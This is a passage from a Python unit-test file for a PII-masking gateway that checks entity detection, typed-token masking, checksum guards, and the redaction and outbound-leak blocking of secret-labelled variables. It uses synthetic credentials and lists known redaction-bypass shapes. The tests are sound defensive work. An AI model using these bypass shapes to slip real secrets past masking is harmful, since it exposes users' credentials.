                preds: list[dict] = []
                for needle, lbl in (
                    ("Jordan Blake", "person"),
                    ("Beacon Bio", "organization"),
                    ("2026-11-18", "date"),
                    ("EUR 500", "monetary amount"),
                ):
                    idx = text.find(needle)
                    if idx != -1:
                        preds.append({"start": idx, "end": idx + len(needle), "label": lbl, "score": 0.92})
                return preds

        gliner_det = GlinerSpanDetector(model=_FakeGlinerModel())
        composite = CompositeEntityDetector([HeuristicEntityDetector(), gliner_det])
        session = AirlockSession("sess-gliner", mode="typed_token", detector=composite)

        # Non-clinical text: GLiNER entities + dates + amounts all masked & round-tripped.
        text_biz = "Jordan Blake leads Beacon Bio on 2026-11-18 with budget EUR 500."
        res_biz = session.mask(text_biz)
        self.assertNotIn("Jordan Blake", res_biz.masked_text)
        self.assertNotIn("Beacon Bio", res_biz.masked_text)
        self.assertNotIn("2026-11-18", res_biz.masked_text)
        self.assertNotIn("EUR 500", res_biz.masked_text)
        self.assertEqual(session.rehydrate(res_biz.masked_text), text_biz)

        # Lab value HbA1c 6.4% stays intact while PII/dates/amounts are typed-token masked and restored.
        sess_clin = AirlockSession("sess-gliner-clin", mode="typed_token", detector=composite)
        text_clin = "Jordan Blake at Beacon Bio has HbA1c 6.4% on 2026-11-18 (lab fee EUR 500)."
        res_clin = sess_clin.mask(text_clin)
        self.assertNotIn("Jordan Blake", res_clin.masked_text)
        self.assertNotIn("Beacon Bio", res_clin.masked_text)
        self.assertIn("HbA1c 6.4%", res_clin.masked_text)
        self.assertEqual(sess_clin.rehydrate(res_clin.masked_text), text_clin)


class NewmeanPiiDetectorAndCompositeTests(unittest.TestCase):
    """Tests for optional lazy-imported NewmeanPiiSpanDetector & CompositeEntityDetector precedence."""

    def test_missing_newmean_pii_fails_closed_and_params_validated(self) -> None:
        from gateway.core import (
            CompositeEntityDetector as CoreComposite,
            NewmeanPiiSpanDetector,
        )

        self.assertIs(CoreComposite, CompositeEntityDetector)
        detector = NewmeanPiiSpanDetector()
        self.assertIsInstance(detector, EntityDetector)

        # Strict parameter validation.
        with self.assertRaises(ValueError):
            NewmeanPiiSpanDetector(size="huge")  # type: ignore[arg-type]
        with self.assertRaises(ValueError):
            NewmeanPiiSpanDetector(sensitivity=2.5)
        with self.assertRaises(ValueError):
            NewmeanPiiSpanDetector(sensitivity=True)  # type: ignore[arg-type]
        with self.assertRaises(ValueError):
            NewmeanPiiSpanDetector(include_level2=1)  # type: ignore[arg-type]

        real_import = builtins.__import__

        def _block_newmean(name: str, *args: object, **kwargs: object) -> object:
            if name == "newmean_pii" or name.startswith("newmean_pii."):
                raise ImportError("simulated missing newmean_pii")
            return real_import(name, *args, **kwargs)

        with mock.patch("builtins.__import__", side_effect=_block_newmean):
            with self.assertRaises(OptionalDependencyError):
                detector.detect("Nora Lindqvist met with NordRail.")

    def test_newmean_label_mappings_level2_and_checksum_guards(self) -> None:
        from gateway.core import NewmeanPiiSpanDetector

        class _FakeSpan:
            def __init__(self, start: int, end: int, label: str, score: float = 0.95) -> None:
                self.start = start
                self.end = end
                self.label = label
                self.score = score

        synth_secret = "tok" + "_syntheticNewmeanSecret998877"
        sample = (
            "Xanthe Kouris (alias X. Kouris) at VeldCore Labs, "
            "742 Evergreen Terrace, "
            "xanthe@veldcore.example, +31 6 9876 5432, "
            "BSN 111222333, badID 111222334, SSN 123-45-6789, badSSN 666-45-6789, "
            "IBAN NL91ABNA0417164300, badIBAN NL00ABNA0417164300, "
            "card 4111 1111 1111 1111, badCard 4111 1111 1111 1112, "
            f"secret {synth_secret}"
        )

        class _FakeNewmeanRedactor:
            def detect(self, text: str) -> list[_FakeSpan]:
                targets = [
                    ("Xanthe Kouris", "PERSON"),
                    ("X. Kouris", "PERSON_L2"),
                    ("VeldCore Labs", "ORG"),
                    ("742 Evergreen Terrace", "ADDRESS"),
                    ("xanthe@veldcore.example", "EMAIL"),
                    ("+31 6 9876 5432", "PHONE"),
                    ("111222333", "ID_NUMBER"),
                    ("111222334", "ID_NUMBER"),
                    ("123-45-6789", "ID_NUMBER"),
                    ("666-45-6789", "ID_NUMBER"),
                    ("NL91ABNA0417164300", "FINANCIAL"),
                    ("NL00ABNA0417164300", "FINANCIAL"),
                    ("4111 1111 1111 1111", "FINANCIAL"),
                    ("4111 1111 1111 1112", "FINANCIAL"),
                    (synth_secret, "SECRET"),
                ]
                out: list[_FakeSpan] = []
                for needle, lbl in targets:
                    idx = text.find(needle)
                    if idx != -1:
                        out.append(_FakeSpan(idx, idx + len(needle), lbl, 0.94))
                return out

        # Default include_level2=False skips PERSON_L2 and enforces checksum guards.
        det_l1 = NewmeanPiiSpanDetector(
            size="small",
            sensitivity=0.2,
            include_level2=False,
            redactor=_FakeNewmeanRedactor(),
        )
        spans_l1 = det_l1.detect(sample)
        by_text_l1 = {sp.text: sp.label for sp in spans_l1}
        self.assertEqual(by_text_l1.get("Xanthe Kouris"), "PERSON")
        self.assertNotIn("X. Kouris", by_text_l1)
        self.assertEqual(by_text_l1.get("VeldCore Labs"), "ORG")
        self.assertEqual(by_text_l1.get("742 Evergreen Terrace"), "LOC")
        self.assertEqual(by_text_l1.get("xanthe@veldcore.example"), "EMAIL")
        self.assertEqual(by_text_l1.get("+31 6 9876 5432"), "PHONE")
        self.assertEqual(by_text_l1.get("111222333"), "NATIONAL_ID")
        self.assertNotIn("111222334", by_text_l1)
        self.assertEqual(by_text_l1.get("123-45-6789"), "NATIONAL_ID")
        self.assertNotIn("666-45-6789", by_text_l1)
        self.assertEqual(by_text_l1.get("NL91ABNA0417164300"), "IBAN")
        self.assertNotIn("NL00ABNA0417164300", by_text_l1)
        self.assertEqual(by_text_l1.get("4111 1111 1111 1111"), "CARD")
        self.assertNotIn("4111 1111 1111 1112", by_text_l1)
        self.assertEqual(by_text_l1.get(synth_secret), "SECRET")

        # include_level2=True maps PERSON_L2 -> PERSON; redactor_factory injection works.
        det_l2 = NewmeanPiiSpanDetector(
            size="nano",
            include_level2=True,
            redactor_factory=_FakeNewmeanRedactor,
        )
        by_text_l2 = {sp.text: sp.label for sp in det_l2.detect(sample)}
        self.assertEqual(by_text_l2.get("X. Kouris"), "PERSON")

        # SECRET from NewmeanPiiSpanDetector is permanently redacted and never restored in AirlockSession.
        sess = AirlockSession("sess-newmean-sec", detector=det_l1)
        res = sess.mask(f"Customer Xanthe Kouris uses {synth_secret}.")
        self.assertNotIn("Xanthe Kouris", res.masked_text)
        self.assertIn("[SECRET_REDACTED]", res.masked_text)
        self.assertNotIn(synth_secret, res.masked_text)
        restored = sess.rehydrate(res.masked_text)
        self.assertIn("Xanthe Kouris", restored)
        self.assertIn("[SECRET_REDACTED]", restored)
        self.assertNotIn(synth_secret, restored)

    def test_composite_detector_hard_floor_and_seeded_always_outrank_ml_ner(self) -> None:
        from gateway.core import NewmeanPiiSpanDetector

        synth_key = "sk" + "-proj-" + "CompositePrecedenceKey1234567890"
        text = f"Contact Helios Bio about key {synth_key} and Xanthe Kouris."

        class _ConflictingNewmean:
            def detect(self, raw: str) -> list[dict]:
                # Deliberately emit overlapping wider/conflicting spans against Hard-Floor & seeded ORG.
                k_idx = raw.index(synth_key)
                org_idx = raw.index("Helios Bio")
                per_idx = raw.index("Xanthe Kouris")
                return [
                    # Wider span overlapping Hard-Floor SECRET
                    {"start": k_idx - 4, "end": k_idx + len(synth_key), "label": "PERSON", "score": 0.99},
                    # Conflicting PERSON label over deterministic seeded ORG
                    {"start": org_idx, "end": org_idx + len("Helios Bio"), "label": "PERSON", "score": 0.99},
                    # Non-overlapping genuine ML PERSON span that heuristic alone might miss
                    {"start": per_idx, "end": per_idx + len("Xanthe Kouris"), "label": "PERSON", "score": 0.96},
                ]

        # Put ML detector FIRST to prove precedence is source-based, not list-order-based!
        composite = CompositeEntityDetector([
            NewmeanPiiSpanDetector(redactor=_ConflictingNewmean()),
            HeuristicEntityDetector(extra_known_orgs=("Helios Bio",)),
        ])
        spans = composite.detect(text, extra_known_orgs=("Helios Bio",))
        by_text = {sp.text: sp for sp in spans}

        self.assertIn(synth_key, by_text)
        self.assertEqual(by_text[synth_key].label, "SECRET")
        self.assertEqual(by_text[synth_key].source, "redactor")

        self.assertIn("Helios Bio", by_text)
        self.assertEqual(by_text["Helios Bio"].label, "ORG")
        self.assertEqual(by_text["Helios Bio"].source, "seeded_org")

        self.assertIn("Xanthe Kouris", by_text)
        self.assertEqual(by_text["Xanthe Kouris"].label, "PERSON")
        self.assertEqual(by_text["Xanthe Kouris"].source, "newmean_pii")

    def test_newmean_direct_iban_card_checksum_guards_and_include_level2_passthrough(self) -> None:
        import types
        from gateway.core import NewmeanPiiSpanDetector

        # 1. Direct custom label_map entries for IBAN and CARD enforce MOD-97 and Luhn checksums.
        sample = (
            "IBANs NL91ABNA0417164300 and NL00ABNA0417164300; "
            "cards 4111 1111 1111 1111 and 4111 1111 1111 1112."
        )

        class _DirectLabelRedactor:
            def detect(self, text: str) -> list[dict]:
                targets = [
                    ("NL91ABNA0417164300", "DIRECT_IBAN"),
                    ("NL00ABNA0417164300", "DIRECT_IBAN"),
                    ("4111 1111 1111 1111", "DIRECT_CARD"),
                    ("4111 1111 1111 1112", "DIRECT_CARD"),
                ]
                return [
                    {"start": text.index(t), "end": text.index(t) + len(t), "label": lbl, "score": 0.95}
                    for t, lbl in targets
                ]

        det_direct = NewmeanPiiSpanDetector(
            label_map={"DIRECT_IBAN": "IBAN", "DIRECT_CARD": "CARD"},
            redactor=_DirectLabelRedactor(),
        )
        by_text = {sp.text: sp.label for sp in det_direct.detect(sample)}
        self.assertEqual(by_text.get("NL91ABNA0417164300"), "IBAN")
        self.assertNotIn("NL00ABNA0417164300", by_text)
        self.assertEqual(by_text.get("4111 1111 1111 1111"), "CARD")
        self.assertNotIn("4111 1111 1111 1112", by_text)

        # 2. _ensure_redactor passes include_level2=self.include_level2 (both True and False) when accepted.
        recorded_calls: list[dict] = []
        fake_mod = types.ModuleType("newmean_pii")

        class _StubRedactor:
            def detect(self, text: str) -> list[dict]:
                return []

        def _fake_create_redactor(
            size: str = "medium",
            sensitivity: float = 0.0,
            include_level2: bool = False,
        ) -> _StubRedactor:
            recorded_calls.append({
                "size": size,
                "sensitivity": sensitivity,
                "include_level2": include_level2,
            })
            return _StubRedactor()

        fake_mod.create_redactor = _fake_create_redactor  # type: ignore[attr-defined]
        with mock.patch.dict(sys.modules, {"newmean_pii": fake_mod}):
            NewmeanPiiSpanDetector(size="small", sensitivity=0.1, include_level2=True).detect("hello")
            NewmeanPiiSpanDetector(size="nano", sensitivity=-0.2, include_level2=False).detect("hello")

        self.assertEqual(
            recorded_calls,
            [
                {"size": "small", "sensitivity": 0.1, "include_level2": True},
                {"size": "nano", "sensitivity": -0.2, "include_level2": False},
            ],
        )

    def test_airlock_config_newmean_pii_enabled_false_skips_loading_and_running_detector(self) -> None:
        import types
        from gateway.core.airlock import (
            AirlockConfig,
            AirlockSession,
            CompositeEntityDetector,
            HeuristicEntityDetector,
            NewmeanPiiSpanDetector,
        )

        # 1. Explicit validation of bool type
        with self.assertRaises(ValueError):
            AirlockConfig(newmean_pii_enabled="false")  # type: ignore[arg-type]

        # 2. When newmean_pii_enabled=False, AirlockSession skips loading/running NewmeanPiiSpanDetector
        #    even when `newmean_pii` is available in sys.modules, while built-in rules remain always on!
        create_calls: list[int] = []
        detect_calls: list[str] = []

        class _TrackingRedactor:
            def detect(self, text: str) -> list[dict]:
                detect_calls.append(text)
                idx = text.find("Zorba Quixote")
                if idx >= 0:
                    return [{"start": idx, "end": idx + len("Zorba Quixote"), "label": "PERSON", "score": 0.99}]
                return []

        fake_mod = types.ModuleType("newmean_pii")

        def _fake_create_redactor(**kwargs: Any) -> _TrackingRedactor:
            create_calls.append(1)
            return _TrackingRedactor()

        fake_mod.create_redactor = _fake_create_redactor  # type: ignore[attr-defined]

        sample = "Contact Zorba Quixote at alice@example.org with IBAN NL91ABNA0417164300."
        with mock.patch.dict(sys.modules, {"newmean_pii": fake_mod}):
            # Disabled -> 0 calls to create_redactor or detect; built-in rules still mask email & hard-redact IBAN!
            sess_off = AirlockSession("nm-off", config=AirlockConfig(newmean_pii_enabled=False))
            res_off = sess_off.mask(sample)
            self.assertEqual(create_calls, [])
            self.assertEqual(detect_calls, [])
            self.assertNotIn("alice@example.org", res_off.masked_text)
            self.assertNotIn("NL91ABNA0417164300", res_off.masked_text)

            # Enabled -> loads & runs NewmeanPiiSpanDetector alongside built-in rules
            sess_on = AirlockSession("nm-on", config=AirlockConfig(newmean_pii_enabled=True))
            res_on = sess_on.mask(sample)
            self.assertEqual(len(create_calls), 1)
            self.assertEqual(len(detect_calls), 1)
            self.assertNotIn("Zorba Quixote", res_on.masked_text)
            self.assertNotIn("alice@example.org", res_on.masked_text)
            self.assertNotIn("NL91ABNA0417164300", res_on.masked_text)

            # Hot-updating sess_on.config to newmean_pii_enabled=False stops calling NewmeanPiiSpanDetector!
            sess_on.config = AirlockConfig(newmean_pii_enabled=False)
            res_hot_off = sess_on.mask("Second message for Zorba Quixote at bob@example.org")
            self.assertEqual(len(detect_calls), 1)
            self.assertNotIn("bob@example.org", res_hot_off.masked_text)

        # 3. CompositeEntityDetector & standalone NewmeanPiiSpanDetector also honor newmean_pii_enabled=False
        manual_detect_calls: list[str] = []

        class _ManualRedactor:
            def detect(self, text: str) -> list[dict]:
                manual_detect_calls.append(text)
                return []

        comp = CompositeEntityDetector([HeuristicEntityDetector(), NewmeanPiiSpanDetector(redactor=_ManualRedactor())])
        sess_comp_off = AirlockSession("nm-comp-off", config=AirlockConfig(newmean_pii_enabled=False), detector=comp)
        res_comp = sess_comp_off.mask("Email carol@example.org")
        self.assertEqual(manual_detect_calls, [])
        self.assertNotIn("carol@example.org", res_comp.masked_text)

    def test_newmean_skips_airlock_placeholders_redaction_markers_and_tool_name_fps(self) -> None:
        from gateway.core.airlock import CompositeEntityDetector, NewmeanPiiSpanDetector

        class _OvereagerNewmeanRedactor:
            """Simulates newmean-pii 1.7.3 false positives on placeholders and AI tool schemas."""

            def detect(self, text: str) -> list[dict[str, Any]]:
                hits: list[dict[str, Any]] = []
                for needle, label in (
                    ("PERSON_59d9c9_72364", "SECRET"),
                    ("EMAIL_a1b2c3d4e5f6", "SECRET"),
                    ("SECRET_REDACTED", "SECRET"),
                    ("Read", "PERSON"),
                    ("Edit", "PERSON"),
                    ("Write", "PERSON"),
                    ("Bash", "PERSON"),
                    ("Grep", "PERSON"),
                    ("Search", "PERSON"),
                    ("Fetch", "PERSON"),
                    ("WebFetch", "PERSON"),
                    ("Analyze", "PERSON"),
                    ("Henrik Vermeer", "PERSON"),
                    ("Sarah Chen", "PERSON"),
                    ("Jan de Vries", "PERSON"),
                    ("Henrik", "PERSON"),
                    ("Sanne", "PERSON"),
                    ("Maria", "PERSON"),
                    ("Jansen", "PERSON"),
                ):
                    pos = 0
                    while True:
                        idx = text.find(needle, pos)
                        if idx < 0:
                            break
                        hits.append({"start": idx, "end": idx + len(needle), "label": label, "score": 1.0})
                        pos = idx + len(needle)
                return hits

        det = NewmeanPiiSpanDetector(redactor=_OvereagerNewmeanRedactor())

        # 1. Existing Airlock placeholders and redaction markers must NEVER be re-flagged
        ph_text = (
            "Check config.env for <<PERSON_59d9c9_72364>>, <<EMAIL_a1b2c3d4e5f6>>, and [SECRET_REDACTED]."
        )
        self.assertEqual(det.detect(ph_text), [])

        # 2. Common single-word tool names and imperative tool descriptions must NOT be flagged as PERSON
        tool_payloads = [
            '{"name": "Read", "description": "Read a local file"}',
            '{"name": "Edit", "description": "Edit a local file"}',
            '{"name": "Write", "description": "Write a local file"}',
            '{"name": "Bash", "description": "Run a bash command"}',
            '{"name": "Grep", "description": "Search code"}',
            '{"name": "Search", "description": "Search local files"}',
            '{"name": "Fetch", "description": "Fetch a URL"}',
            '{"name": "WebFetch", "description": "WebFetch a page"}',
            '{"name": "Analyze", "description": "Analyze a local file"}',
        ]
        for payload in tool_payloads:
            self.assertEqual(det.detect(payload), [], f"Unexpected FP on tool payload: {payload}")

        # 3. All real multi-word AND single person names remain 100% detected
        prose = "Henrik Vermeer met Sarah Chen and Jan de Vries. Ask Henrik, Sanne, Maria, and Jansen."
        spans = det.detect(prose)
        detected_persons = [sp.text for sp in spans if sp.label == "PERSON"]
        for expected_name in ("Henrik Vermeer", "Sarah Chen", "Jan de Vries", "Henrik", "Sanne", "Maria", "Jansen"):
            self.assertIn(expected_name, detected_persons)

        # 4. End-to-end AirlockSession + leak guard passes cleanly on Anthropic tool JSON
        sess = AirlockSession("sess-tool-no-fp", detector=CompositeEntityDetector([HeuristicEntityDetector(), det]))
        tool_json = '{"name": "Read", "description": "Read a local file", "input_schema": {"type": "object"}}'
        res = sess.mask(tool_json)
        self.assertEqual(res.masked_text, tool_json)
        sess.verify_no_outbound_leaks(res.masked_text, res.spans)

    def test_newmean_strict_placeholder_allowlist_containment_and_person_preservation(self) -> None:
        from gateway.core.airlock import NewmeanPiiSpanDetector

        class _TargetedNewmeanRedactor:
            def __init__(self, needles: Sequence[tuple[str, str]]) -> None:
                self._needles = tuple(needles)

            def detect(self, text: str) -> list[dict[str, Any]]:
                hits: list[dict[str, Any]] = []
                for needle, label in self._needles:
                    pos = 0
                    while True:
                        idx = text.find(needle, pos)
                        if idx < 0:
                            break
                        hits.append({"start": idx, "end": idx + len(needle), "label": label, "score": 1.0})
                        pos = idx + len(needle)
                return hits

        # P1 #1: Non-allowlisted <<...>> / [..._REDACTED] and partial-overlap real secrets MUST still be detected
        secret_det = NewmeanPiiSpanDetector(
            redactor=_TargetedNewmeanRedactor((
                ("<<MYKEY_deadbeef12345678>>", "SECRET"),
                ("deadbeef12345678", "SECRET"),
                ("[SUPERSECRETTOKEN99887766_REDACTED]", "SECRET"),
                ("SUPERSECRETTOKEN99887766", "SECRET"),
                ("[SECRET_REDACTED]real-secret-123", "SECRET"),
                ("<<PERSON_59d9c9_72364>>real-secret", "SECRET"),
                ("PERSON_59d9c9_72364", "SECRET"),
                ("SECRET_REDACTED", "SECRET"),
            ))
        )

        # Allowlisted placeholder/marker strictly containing the span is skipped
        self.assertEqual(secret_det.detect("Only <<PERSON_59d9c9_72364>> and [SECRET_REDACTED]."), [])

        # Non-allowlisted <<MYKEY_...>> MUST NOT be skipped
        mykey_spans = secret_det.detect("Token <<MYKEY_deadbeef12345678>> leaked.")
        self.assertTrue(any(sp.label == "SECRET" and "deadbeef12345678" in sp.text for sp in mykey_spans))

        # Non-allowlisted [SUPERSECRETTOKEN..._REDACTED] MUST NOT be skipped
        super_spans = secret_det.detect("Token [SUPERSECRETTOKEN99887766_REDACTED] leaked.")
        self.assertTrue(any(sp.label == "SECRET" and "SUPERSECRETTOKEN99887766" in sp.text for sp in super_spans))

        # Partial-overlap adjacent real secret MUST NOT be skipped (strict containment only)
        adj_redacted = secret_det.detect("Value: [SECRET_REDACTED]real-secret-123")
        self.assertTrue(any(sp.label == "SECRET" and "real-secret-123" in sp.text for sp in adj_redacted))
        adj_placeholder = secret_det.detect("Value: <<PERSON_59d9c9_72364>>real-secret")
        self.assertTrue(any(sp.label == "SECRET" and "real-secret" in sp.text for sp in adj_placeholder))

        # P1 #2: ALL-CAPS known names, prefixed surnames, non-Western names in JSON & prose MUST be detected
        person_det = NewmeanPiiSpanDetector(
            redactor=_TargetedNewmeanRedactor((
                ("MARIA", "PERSON"),
                ("SARAH", "PERSON"),
                ("JANSEN", "PERSON"),
                ("VERMEER", "PERSON"),
                ("HENRIK", "PERSON"),
                ("DeVries", "PERSON"),
                ("VanDerBerg", "PERSON"),
                ("DiCaprio", "PERSON"),
                ("LaRoche", "PERSON"),
                ("LeBlanc", "PERSON"),
                ("Kwame", "PERSON"),
                ("Zeynep", "PERSON"),
                ("Ximena", "PERSON"),
                ("Read", "PERSON"),
                ("Write", "PERSON"),
                ("Edit", "PERSON"),
                ("Bash", "PERSON"),
                ("Grep", "PERSON"),
                ("Analyze", "PERSON"),
                ("Inspect", "PERSON"),
                ("Review", "PERSON"),
                ("Search", "PERSON"),
                ("Fetch", "PERSON"),
                ("CustomTool", "PERSON"),
                ("Foobar", "PERSON"),
            ))
        )

        all_caps_1 = [sp.text for sp in person_det.detect("Contact MARIA about the invoice from SARAH.")]
        self.assertEqual(all_caps_1, ["MARIA", "SARAH"])

        all_caps_2 = [sp.text for sp in person_det.detect("JANSEN and VERMEER signed with HENRIK.")]
        self.assertEqual(all_caps_2, ["JANSEN", "VERMEER", "HENRIK"])

        prefixed = [
            sp.text
            for sp in person_det.detect("Meet DeVries, VanDerBerg, DiCaprio, LaRoche, and LeBlanc.")
        ]
        self.assertEqual(prefixed, ["DeVries", "VanDerBerg", "DiCaprio", "LaRoche", "LeBlanc"])

        self.assertEqual(
            [sp.text for sp in person_det.detect('{"name": "Kwame", "type": "patient"}')],
            ["Kwame"],
        )
        self.assertEqual(
            [sp.text for sp in person_det.detect('{"name": "Zeynep", "description": "Primary client contact"}')],
            ["Zeynep"],
        )
        self.assertEqual(
            [sp.text for sp in person_det.detect("Zeynep my colleague sent the file.")],
            ["Zeynep"],
        )
        self.assertEqual(
            [sp.text for sp in person_det.detect("Ximena a friend from Madrid called.")],
            ["Ximena"],
        )

        # Tool schemas and imperative/tool verbs MUST stay filtered
        for tool_text in (
            '{"name": "Read", "description": "Read a local file", "input_schema": {"type": "object"}}',
            '{"name": "Foobar", "description": "Inspect files", "input_schema": {"type": "object"}}',
            '{"name": "Foobar", "parameters": {"type": "object"}}',
            '{"name": "Foobar", "type": "function"}',
            '{"name": "CustomTool", "description": "Run check", "type": "tool"}',
            "Read",
            "Write",
            "Edit",
            "Bash",
            "Grep",
            "Analyze",
            "Inspect",
            "Review",
            "Search",
            "Fetch",
        ):
            self.assertEqual(person_det.detect(tool_text), [], f"Unexpected FP on: {tool_text}")


class HygieneAndLazyImportTests(unittest.TestCase):
    """Ensure zero hard third-party imports and zero personal/private strings in core/airlock.py."""

    def test_no_eager_optional_deps_and_public_safe_source(self) -> None:
        airlock_path = REPO_ROOT / "gateway" / "core" / "airlock.py"
        source = airlock_path.read_text(encoding="utf-8")

        # Never hardcode personal user home paths or private allowlist constants.
        self.assertIsNone(
            re.search(r"(?:" + "/" + r"Users/[A-Za-z0-9._-]+|" + "/" + r"home/[A-Za-z0-9._-]+|C:\\" + r"Users\\[A-Za-z0-9._-]+)", source),
            "Hardcoded personal home path found in core/airlock.py",
        )
        self.assertNotIn("MAILBOX_LABELS", source)
        self.assertNotIn("os.chmod(", source)

        # Optional deps must not be imported at top-level.
        for line in source.splitlines():
            stripped = line.strip()
            if stripped.startswith(("import ", "from ")) and not line.startswith(" "):
                self.assertNotIn("cryptography", stripped)
                self.assertNotIn("gliner", stripped)

    def test_balanced_paren_urls_nested_userinfo_and_date_in_url_secrets(self) -> None:
        from gateway.core.airlock import AirlockConfig, AirlockSecurityError, AirlockSession

        cases = [
            (
                "https://app.example/2026-07-01/wiki(v1)?token=mySecret123456",
                "mySecret123456",
            ),
            (
                "https://app.example/2026-07-01/r?next=https%3A%2F%2Fadmin%3Apass123%40db.example%2Fdata",
                "pass123",
            ),
            (
                "https://app.example/2026-07-01/u?who=alice%40company.example",
                "alice%40company.example",
            ),
        ]
        mode = "typed_token"
        for idx, (url, secret_sub) in enumerate(cases):
            sess = AirlockSession(f"sess-url-{mode}-{idx}", config=AirlockConfig(mode=mode))
            res = sess.mask(f"Check {url} please.")
            self.assertNotIn(secret_sub, res.masked_text)
            self.assertNotIn("alice@company.example", res.masked_text)
            # Rehydration Oracle must keep tokens inside URLs un-restored (never leak vaulted values into URLs).
            rehydrated = sess.rehydrate(res.masked_text)
            self.assertEqual(rehydrated, res.masked_text)
            self.assertNotIn(secret_sub, rehydrated)
            self.assertNotIn("alice@company.example", rehydrated)
            self.assertGreater(sess.rehydration_oracle_blocked_count, 0)

            # Direct outbound leak guard MUST fail closed even if a date mask sits before the query.
            date_mask = sess.vault.real_to_mask.get("2026-07-01", "2026-07-01")
            tampered = f"Check {url.replace('2026-07-01', date_mask)} please."
            with self.assertRaises(AirlockSecurityError, msg=f"expected fail-closed for {mode}/{url}"):
                sess.verify_no_outbound_leaks(tampered)

    def test_public_software_and_browser_names_not_overmasked_as_loc(self) -> None:
        from gateway.core.airlock import AirlockConfig, AirlockSession

        sample = (
            "I checked the link from Google Maps and opened it in Chrome, "
            "posted notes in Slack, and pushed code to GitHub from Rotterdam."
        )
        mode = "typed_token"
        sess = AirlockSession(f"sess-soft-{mode}", config=AirlockConfig(mode=mode))
        res = sess.mask(sample)
        for public_tool in ("Google Maps", "Chrome", "Slack", "GitHub"):
            self.assertIn(public_tool, res.masked_text, f"{public_tool!r} was over-masked in {mode}")
        self.assertNotIn("Rotterdam", res.masked_text, f"Real city leaked in {mode}")
        self.assertEqual(sess.rehydrate(res.masked_text), sample)

    def test_prefixed_secret_variable_names_masked_and_leak_guarded_with_fp_protection(self) -> None:
        """P0 #1 regression: prefixed secret vars redact reliably without false positives on code/config."""
        import time
        from gateway.core.airlock import _LABELED_SECRET_RE

        secret_cases = [
            ('DB_PASSWORD = "super-secret-value-123"', "super-secret-value-123"),
            ("DB_PASSWORD=super-secret-value-123", "super-secret-value-123"),
            ('SMTP_PASSWORD: "mailPass!9876"', "mailPass!9876"),
            ("POSTGRES_PASSWORD=pg_secret_val_42", "pg_secret_val_42"),
            ('REDIS_PASSWD="redisAuthPass99"', "redisAuthPass99"),
            ('MY_CLIENT_SECRET = "cli_sec_value_999"', "cli_sec_value_999"),
            ('STRIPE_SECRET_KEY = "sk_demo_abc123"', "sk_demo_abc123"),
            ('STRIPE_KEY: "sk_demo_abc123"', "sk_demo_abc123"),
            ('stripe_key: "sk_demo_abc123"', "sk_demo_abc123"),
            ('API_TOKEN = "tok_demo_xyz789"', "tok_demo_xyz789"),
            ("AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY", "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
            ('SIGNING_KEY = "hmac-signing-secret-42"', "hmac-signing-secret-42"),
            ('ENCRYPTION_KEY: "aes256-enc-secret-val"', "aes256-enc-secret-val"),
            ('WEBHOOK_SECRET = "wh_secret_demo_12345"', "wh_secret_demo_12345"),
            ("ACCESS_TOKEN=access_val_987654", "access_val_987654"),
            ('REFRESH_TOKEN="refresh_val_987654"', "refresh_val_987654"),
            ("AUTH_TOKEN: auth_val_987654", "auth_val_987654"),
            ('PRIVATE_KEY = "priv_key_val_98765"', "priv_key_val_98765"),
            ('API_KEY = "my_api_key_val_123"', "my_api_key_val_123"),
            ('PASSWORD = "myP@ssword123"', "myP@ssword123"),
            ('WACHTWOORD: "GeheimWachtwoord99!"', "GeheimWachtwoord99!"),
            ('PASSPHRASE = "correct-horse-battery"', "correct-horse-battery"),
            ('{"DB_PASSWORD": "json-secret-val-123"}', "json-secret-val-123"),
            # P0-1: placeholder-prefix bypasses (quoted & unquoted) + invalid <<FAKE_...>> label
            ('DB_PASSWORD="[SECRET_REDACTED]real-secret-123"', "real-secret-123"),
            ('DB_PASSWORD="<<SECRET_a1b2c3_1>>real-secret-123"', "real-secret-123"),
            ('API_TOKEN="[X_REDACTED]tok-demo-secret-999"', "tok-demo-secret-999"),
            ("DB_PASSWORD=[SECRET_REDACTED]real-secret-123", "real-secret-123"),
            ("DB_PASSWORD=<<SECRET_a1b2c3_1>>real-secret-123", "real-secret-123"),
            ('DB_PASSWORD="<<FAKE_a1b2c3_1>>"', "<<FAKE_a1b2c3_1>>"),
            # P1-1: unquoted secrets containing '(' must still be redacted
            ("DB_PASSWORD=myPass(word)123", "myPass(word)123"),
            ("DB_PASSWORD=myPass(123456", "myPass(123456"),
            ("API_TOKEN=secretTok(987654", "secretTok(987654"),
            ("DB_PASSWORD = secret_val(abc)", "secret_val(abc)"),
            # Round-1 P1-2: close _CODE_EXPR_VALUE_PAT & _QUERY_PARAM_SPLIT_RE bypasses
            ("DB_PASSWORD=my.Pass(word)", "my.Pass(word)"),
            ("DB_PASSWORD=myPass()", "myPass()"),
            ("password = my_obj.get_pw(SuperSecret99!)", "my_obj.get_pw(SuperSecret99!)"),
            ("DB_PASSWORD=Tr0ub4dor&a=3!Synth", "Tr0ub4dor&a=3!Synth"),
            ("DB_PASSWORD=abc12&x=999", "abc12&x=999"),
            # P2-1: leading underscores on secret keys
            ('_DB_PASSWORD="secretvalue123"', "secretvalue123"),
            ('__API_KEY="secretvalue123"', "secretvalue123"),
        ]
        for idx, (sample, raw_val) in enumerate(secret_cases):
            with self.subTest(sample=sample):
                sess_hard = AirlockSession(
                    f"sec-hard-{idx}",
                    config=AirlockConfig(mode="typed_token"),
                )
                res_hard = sess_hard.mask(sample)
                self.assertIn("[SECRET_REDACTED]", res_hard.masked_text)
                self.assertNotIn(raw_val, res_hard.masked_text)
                self.assertEqual(sess_hard.vault.size, 0)

                sess = AirlockSession(
                    f"sec-typed-{idx}",
                    config=AirlockConfig(mode="typed_token", hard_redact_secrets=False),
                )
                res = sess.mask(sample)
                self.assertNotIn(raw_val, res.masked_text)
                self.assertEqual(sess.rehydrate(res.masked_text), sample)
                with self.assertRaises(AirlockSecurityError):
                    sess.verify_no_outbound_leaks(sample)

        non_secret_cases = [
            'primary_key = "user_uuid_column"',
            'foreign_key = "account_id_ref"',
            'sort_key = "created_at_desc"',
            'cache_key = "users:list:v2"',
            'public_key = "ssh-ed25519-pub-placeholder"',
            'ssh_public_key = "ssh-ed25519-pub-placeholder"',
            'dict_key = "alpha_beta_gamma"',
            'map_key = "region_eu_west"',
            'key_name = "default_signing_alias"',
            'key_id = "kid_2026_primary"',
            "max_tokens = 409600",
            'token_count = "1234567"',
            'token_type = "bearer_jwt_type"',
